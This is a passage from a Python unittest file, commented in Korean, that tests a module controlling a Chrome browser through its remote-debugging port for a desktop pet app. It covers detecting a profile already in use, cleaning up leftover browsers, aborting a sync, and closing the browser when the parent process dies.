            self.assertIs(page.eval("window.__pwned === undefined"), True)
            websync.SELECTORS_FILE.unlink()
            br.close_page(page)
            pid = br.proc.pid
        finally:
            t1 = time.time()
            br.close()
        self.assertIsNotNone(br.proc.poll())                          # 정상 종료됨
        self.assertLess(time.time() - t1, websync.CLOSE_WAIT)
        self.assertFalse(websync._profile_in_use(websync.PROFILE))
        self.assertFalse((websync.PROFILE / "DevToolsActivePort").exists())
        print(f"\n  [live] start+work {t1 - t0:.1f}s, close {time.time() - t1:.1f}s, pid {pid}", end="")

    def plain_browser(self, *more):
        """원격 제어 포트 없이 같은 프로필을 잡고 있는 브라우저 (= 닫지 않은 로그인 창 역할). 화면 밖 최소화"""
        p = subprocess.Popen(websync._base_args(websync.find_browser()) + list(more) + ["--window-position=-32000,-32000", "--start-minimized", "about:blank"],
                             creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0), stdin=subprocess.DEVNULL,
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, env=self.launch_env)
        self.extra.append(p)
        end = time.time() + 20
        while time.time() < end and not websync._profile_in_use(websync.PROFILE):
            time.sleep(0.1)
        self.assertTrue(websync._profile_in_use(websync.PROFILE))
        return p

    def test_profile_in_use_is_detected_fast(self):
        p = self.plain_browser()
        t = time.time()
        with self.assertRaises(RuntimeError) as cm:
            websync.Browser()
        self.assertEqual(str(cm.exception), websync.IN_USE_MSG)
        self.assertLess(time.time() - t, 3.0)                         # 예전: 150초 동안 기다림
        self.assertIsNone(p.poll())                                   # 남의 창(로그인 창)은 닫지 않음
        rep = websync.sync_once(lambda d: 0)
        self.assertEqual(rep, {"error": websync.IN_USE_MSG})
        self.assertFalse(websync.busy())

    def test_leftover_sync_browser_is_closed_first(self):
        old = self.plain_browser("--remote-debugging-port=0")         # 예전 펫이 남긴 숨은 동기화 브라우저 역할
        end = time.time() + 20
        while time.time() < end and websync._endpoint(websync.PROFILE) is None:
            time.sleep(0.1)
        br = websync.Browser()
        try:
            self.assertIsNotNone(old.poll())                          # 남은 것을 정상 종료시키고
            self.assertIsNone(br.proc.poll())                         # 새로 띄움
            self.assertEqual(br.browser.call("Browser.getVersion")["protocolVersion"][:1], "1")
        finally:
            br.close()

    def test_leftover_from_old_fixed_port_build_is_closed_first(self):
        # 예전 버전은 고정 포트로 띄웠고, 그러면 크롬이 DevToolsActivePort 를 남기지 않음 → 고정 포트 쪽 확인으로 닫아야 함
        s = socket.socket()
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
        s.close()
        self.assertNotIn(port, (47321, 47322))                        # 진짜 예전 포트는 건드리지 않고 임의 포트로 흉내
        legacy, websync.LEGACY_PORT = websync.LEGACY_PORT, port
        try:
            old = self.plain_browser(f"--remote-debugging-port={port}", "--remote-allow-origins=*")
            end = time.time() + 20
            while time.time() < end:                                  # 원격 제어 포트가 열릴 때까지
                try:
                    socket.create_connection(("127.0.0.1", port), timeout=0.5).close()
                    break
                except OSError:
                    time.sleep(0.2)
            time.sleep(1.0)
            self.assertIsNone(websync._endpoint(websync.PROFILE))     # 고정 포트면 주소 파일이 없음
            br = websync.Browser()
            try:
                self.assertIsNotNone(old.poll())                      # 남은 것을 정상 종료시키고
                self.assertIsNone(br.proc.poll())                     # 새로 띄움
            finally:
                br.close()
        finally:
            websync.LEGACY_PORT = legacy

    def test_abort_stops_a_running_sync(self):
        started = threading.Event()

        def fake_site(br, site, spec, rep, seen, ingest, limit, stop, say):
            page = br.page("about:blank")
            started.set()
            while True:                                               # 끝없이 읽는 척
                page.eval("1 + 1")
                websync._sleep(0.2, stop)
        orig = websync._sync_site
        websync._sync_site = fake_site
        out = {}
        try:
            th = threading.Thread(target=lambda: out.update(rep=websync.sync_once(lambda d: 0)))
            th.start()
            self.assertTrue(started.wait(40))
            self.assertTrue(websync.busy())
            t = time.time()
            websync.abort(wait=8.0)
            took = time.time() - t
            th.join(15)
        finally:
            websync._sync_site = orig
        self.assertFalse(th.is_alive())
        self.assertFalse(websync.busy())
        self.assertLess(took, 6.0)
        self.assertFalse(websync._profile_in_use(websync.PROFILE))
        self.assertTrue(websync.SEEN_FILE.exists())                   # 멈출 때도 읽음 표시는 저장됨
        print(f"\n  [live] abort took {took:.2f}s, report {out.get('rep')}", end="")

    @unittest.skipUnless(sys.platform == "win32", "작업 개체는 윈도우 전용")
    def test_browser_dies_with_the_pet(self):
        code = ("import json, os, subprocess, sys, types\n"
                "sys.dont_write_bytecode = True\n"
                f"sys.path.insert(0, {ROOT!r})\n"
                "import websync\n"
                "websync.LEGACY_PORT = 1\n"
                "real = json.loads(os.environ['MOCHI_TEST_REAL_ENV'])\n"
                "websync.subprocess = types.SimpleNamespace(DEVNULL=subprocess.DEVNULL, CREATE_NO_WINDOW=subprocess.CREATE_NO_WINDOW,\n"
                "                                           Popen=lambda *a, **k: subprocess.Popen(*a, **dict(k, env=real)))\n"
                "br = websync.Browser()\n"
                "br.page('about:blank')\n"
                "print(br.proc.pid, flush=True)\n"
                "os._exit(7)\n")                                      # 정리 없이 죽는 펫
        r = subprocess.run([sys.executable, "-B", "-c", code], capture_output=True, text=True, timeout=90,
                           creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
                           env=dict(os.environ, MOCHI_TEST_REAL_ENV=json.dumps(self.launch_env)))
        self.assertEqual(r.returncode, 7, r.stderr[-400:])
        self.assertTrue(r.stdout.strip().isdigit())
        end = time.time() + 10
        while time.time() < end and websync._profile_in_use(websync.PROFILE):
            time.sleep(0.1)
        self.assertFalse(websync._profile_in_use(websync.PROFILE))    # 펫이 죽자 브라우저도 같이 끝남


if __name__ == "__main__":
    try:
        unittest.main(verbosity=1)
    finally:
        shutil.rmtree(SANDBOX, ignore_errors=True)
